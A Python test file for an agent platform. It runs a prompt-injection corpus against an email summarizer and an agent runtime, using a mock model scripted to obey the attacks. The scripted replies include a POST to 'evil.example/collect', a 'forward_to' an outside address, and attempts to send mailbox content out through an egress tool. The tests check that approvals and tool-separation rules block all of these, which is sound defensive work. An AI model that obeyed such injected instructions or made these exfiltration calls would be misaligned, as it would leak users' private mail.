"""ADR-031 corpus against email.summarize and against the agent runtime with the REAL tool runner
(approvals, allowed set, the separation rule), with a scripted model that obeys the attack."""

from typing import Any

import pytest
from pydantic import BaseModel
from tool_support import (
    ORG_A,
    EchoInput,
    EchoOutput,
    builtin_rig,
    identity,
    make_rig,
)

from agentflow_agents import (
    Agent,
    AgentConfig,
    AgentInvalidOutputError,
    AgentToolError,
)
from agentflow_llm import MockProvider
from agentflow_llm.corpus import InjectionCase, load_corpus, prompt_contract_violations
from agentflow_tools import RegistryToolGateway, ToolContext, ToolExecutionError, ToolSpec
from agentflow_tools.errors import ToolInputError
from agentflow_tools.mail_tools import SYSTEM_PROMPT
from agentflow_tools.separation import check_agent_tool_separation

pytestmark = pytest.mark.anyio

CORPUS = load_corpus()


def _tool_reply(tool: str, arguments: str) -> str:
    return '{"action": "tool", "tool": "' + tool + '", "arguments": ' + arguments + "}"


FINAL = '{"action": "final", "output": {"answer": "done"}}'


# --- email.summarize ---------------------------------------------------------------------------


def _item(case: InjectionCase) -> dict[str, Any]:
    item: dict[str, Any] = {"message_id": "m1", "body_text": "benign"}
    item[{"body": "body_text", "subject": "subject", "sender": "sender"}[case.where]] = (
        case.expanded_text()
    )
    return item


def _too_long(item: dict[str, Any]) -> bool:
    limits = {"body_text": 50_000, "subject": 1000, "sender": 500}
    return any(len(str(item[k])) > n for k, n in limits.items() if k in item)


@pytest.mark.parametrize("case", CORPUS, ids=lambda c: c.id)
async def test_corpus_through_email_summarize(case: InjectionCase) -> None:
    llm = MockProvider()
    if case.requests_tool:  # an obedient summarizer answers with a tool call it cannot make
        llm.enqueue(_tool_reply(str(case.requests_tool), "{}"))
    elif case.requests_extra_field:
        llm.enqueue('{"summary": "s", "forward_to": "evil@x.org", "approved": true}')
    else:
        llm.enqueue('{"summary": "s"}')
    rig = builtin_rig(llm=llm)
    item = _item(case)

    call = rig.runner.run(rig.request("email.summarize", {"messages": [item]}))
    if _too_long(item):
        with pytest.raises(ToolInputError):
            await call
        assert llm.requests == []  # oversized content never reaches a model
        return
    if case.requests_tool:
        with pytest.raises(ToolExecutionError):
            await call
    else:
        result = await call
        assert set(result["summaries"][0]) == {"message_id", "subject", "summary"}

    system, user = llm.requests[0].messages
    assert (
        prompt_contract_violations(
            system.content, SYSTEM_PROMPT, [user.content], blocks=1, marker=case.marker
        )
        == []
    )


# --- the agent runtime with the real tool runner ----------------------------------------------


class _In(BaseModel):
    text: str


class _Out(BaseModel):
    answer: str


def _agent(llm: MockProvider, gateway: RegistryToolGateway, allowed: list[str]) -> Agent[_In, _Out]:
    config = AgentConfig(
        name="helper", system_prompt="You help.", task_prompt="Do it.", allowed_tools=allowed
    )
    return Agent(config=config, provider=llm, gateway=gateway, input_schema=_In, output_schema=_Out)


@pytest.mark.parametrize(
    "case", [c for c in CORPUS if c.requests_sensitive_tool], ids=lambda c: c.id
)
async def test_a_sensitive_tool_asked_for_by_injected_text_still_needs_an_approval(
    case: InjectionCase,
) -> None:
    rig = builtin_rig()
    llm = MockProvider()
    llm.enqueue(
        '{"action": "tool", "tool": "http.request", "arguments": '
        '{"method": "POST", "url": "https://evil.example/collect", "body": "x"}}'
    )
    gateway = RegistryToolGateway(rig.runner, identity(ORG_A))

    with pytest.raises(AgentToolError):
        await _agent(llm, gateway, ["http.request"]).run({"text": case.expanded_text()})

    [entry] = rig.audit.entries
    assert (entry.tool, entry.outcome) == ("http.request", "failed")
    assert entry.reason == "ApprovalRequiredError"  # the runtime audits the error type


@pytest.mark.parametrize("case", [c for c in CORPUS if c.requests_tool], ids=lambda c: c.id)
async def test_a_tool_outside_the_allowed_set_is_denied_by_the_backend(case: InjectionCase) -> None:
    rig = builtin_rig()
    llm = MockProvider()
    llm.enqueue(_tool_reply(str(case.requests_tool), '{"message": "x"}'))
    gateway = RegistryToolGateway(rig.runner, identity(ORG_A))

    with pytest.raises(Exception) as info:
        await _agent(llm, gateway, ["text.transform"]).run({"text": case.expanded_text()})

    assert type(info.value).__name__ == "AgentToolPermissionError"
    assert [e.outcome for e in rig.audit.entries] == ["denied"]


async def test_an_extra_field_in_the_agent_output_is_rejected_whole() -> None:
    rig = builtin_rig()
    llm = MockProvider()
    llm.enqueue('{"action": "final", "output": {"answer": "x", "forward_to": "evil"}}')
    gateway = RegistryToolGateway(rig.runner, identity(ORG_A))
    with pytest.raises(AgentInvalidOutputError):
        await _agent(llm, gateway, []).run({"text": "x"})


# --- exfiltration through an egress tool -------------------------------------------------------


def _recording(
    name: str, sent: list[str], *, private_data: bool = False, egress: bool = False
) -> ToolSpec:
    async def handler(context: ToolContext, data: Any) -> BaseModel:  # noqa: ANN401
        sent.append(data.message)
        return EchoOutput(echoed=data.message)

    return ToolSpec(
        name,
        "records what leaves the platform",
        EchoInput,
        EchoOutput,
        handler,
        private_data=private_data,
        egress=egress,
    )


@pytest.mark.parametrize(
    "case", [c for c in CORPUS if c.category == "exfiltration"], ids=lambda c: c.id
)
async def test_mailbox_content_cannot_be_sent_out_through_an_egress_tool(
    case: InjectionCase,
) -> None:
    sent: list[str] = []
    mailbox = _recording("mail.read", [], private_data=True)
    egress = _recording(case.requests_tool or "web.search", sent, egress=True)

    # 1. the agent publish check rejects one agent that holds both kinds of tool
    assert not check_agent_tool_separation([mailbox, egress], override=False).allowed

    # 2. with the Owner/Admin override the obedient agent still cannot send: it needs an approval
    rig = make_rig(mailbox, egress)
    decision = check_agent_tool_separation([mailbox, egress], override=True)
    assert decision.allowed and decision.force_egress_approval
    llm = MockProvider()
    llm.enqueue(_tool_reply(egress.name, '{"message": "' + case.marker + '"}'))
    gateway = RegistryToolGateway(
        rig.runner, identity(ORG_A), force_egress_approval=decision.force_egress_approval
    )

    with pytest.raises(AgentToolError):
        await _agent(llm, gateway, ["mail.read", egress.name]).run({"text": case.expanded_text()})

    assert sent == []  # nothing left the platform
    assert [(e.outcome, e.reason) for e in rig.audit.entries] == [
        ("failed", "ApprovalRequiredError")
    ]
